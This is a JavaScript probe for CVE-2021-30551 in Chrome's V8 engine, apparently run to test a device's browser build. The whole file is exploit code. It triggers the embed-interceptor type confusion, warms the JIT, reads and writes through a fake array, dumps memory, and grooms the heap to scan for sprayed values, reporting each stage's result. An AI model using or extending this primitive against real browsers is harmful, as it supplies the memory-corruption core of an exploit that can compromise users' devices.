// CVE-2021-30551 probe: does the DEVICE build have the buggy interceptor path?
// The fix (SetSuperProperty re-lookup) landed in 91.0.4472.101 and was
// cherry-picked into the 9.0 branch at some point -- device is 90.0.4430.225,
// unknown whether pre- or post-cherry-pick. Desktop Chrome 156 probe says
// CLEAN there (no fake-array reads). This test decides the device.
//
// P0: end-state of both corrupted pairs (typeof of corrupted_prop)
// P1: SELF-PROBE -- warm TurboFan on object_2's own map, write via o2, read
//     back via o2. No map-check confounder (gist warms on o1 whose map is
//     deprecated by handler #2, so the gist-exact scan can deopt before the
//     fake-array read ever runs).
// P2: region dump -- what actually lives at the fake elements pointer
//     (high 32 bits of value_2 = 0x0808C829 -> cage+0x0808C828).
// P3: groomed scan -- allocate 3000 [13.37,13.38] arrays, scan 300k slots.
// P4: gist-exact cross-probe -- warm on o1, write o1, read o2 (deopt-prone).
(function () {
  var rep = function (k, v) { try { report(k, v); } catch (e) {} };
  var out = {};
  try {
    var V2 = 5.8636505369363415e-270;
    var array = [1.1];
    array.prop = 1;
    global_object = {};
    var embedsFired = 0;

    function setPropertyViaEmbed(object, value, handler) {
      var embed = document.createElement('embed');
      embed.onload = handler;
      embed.type = 'text/html';
      Object.setPrototypeOf(global_object, embed);
      document.body.appendChild(embed);
      object.corrupted_prop = value;
      embed.remove();
    }

    function jit(object, idx, value) {
      if (value) object.corrupted_prop[idx] = value;
      return object.corrupted_prop[idx];
    }

    // --- build gist-exact pair (handler #2 deprecates object_1's map) ---
    var o1 = { __proto__: global_object };
    o1.regular_prop = 1;
    setPropertyViaEmbed(o1, V2, function () {
      embedsFired++;
      Object.setPrototypeOf(global_object, null);
      o1.corrupted_prop = array;
    });
    var o2 = { __proto__: global_object };
    o2.regular_prop = 1;
    setPropertyViaEmbed(o2, V2, function () {
      embedsFired++;
      Object.setPrototypeOf(global_object, null);
      o2.corrupted_prop = array;
      o1.regular_prop = 1.1; // deprecate o1's map (gist exact)
    });

    out.embedsFired = embedsFired;
    out.P0_endstate = [typeof o1.corrupted_prop, typeof o2.corrupted_prop];

    // --- P1: SELF-PROBE on o2 (warm on o2's own map -> no deopt confounder) ---
    out.P1_warmFirst = jit(o2, 0, 1.1); // interpreted first call
    for (var i = 0; i < 100000; ++i) jit(o2, 0, 1.1);
    jit(o2, 5, 77.7);
    out.P1_selfProbe = jit(o2, 5, 0); // 77.7 => fake-array read FIRES on device

    // --- P2: region dump via o2 (what's at the fake elements pointer?) ---
    var region = [];
    for (var i = 0; i < 16; ++i) region.push(jit(o2, i, 0));
    out.P2_region16 = region;

    // --- P3: groomed scan for 13.37 ---
    var groom = [];
    for (var g = 0; g < 3000; ++g) groom.push([13.37, 13.38]);
    out.P3_scan = -1;
    for (var i = 0; i < 300000; ++i) {
      if (jit(o2, i, 0) == 13.37) { out.P3_scan = i; break; }
    }

    // --- P4: gist-exact cross-probe (warm o1, write o1, read o2) ---
    out.P4_warmFirst = jit(o1, 0, 1.1);
    for (var i = 0; i < 100000; ++i) jit(o1, 0, 1.1);
    jit(o1, 6, 88.8);
    out.P4_crossProbe = jit(o2, 6, 0); // 88.8 => fires despite map deopt

    rep('PROBE', JSON.stringify(out));
  } catch (e) {
    rep('PROBE_ERR', String((e && e.stack) || e));
  }
})();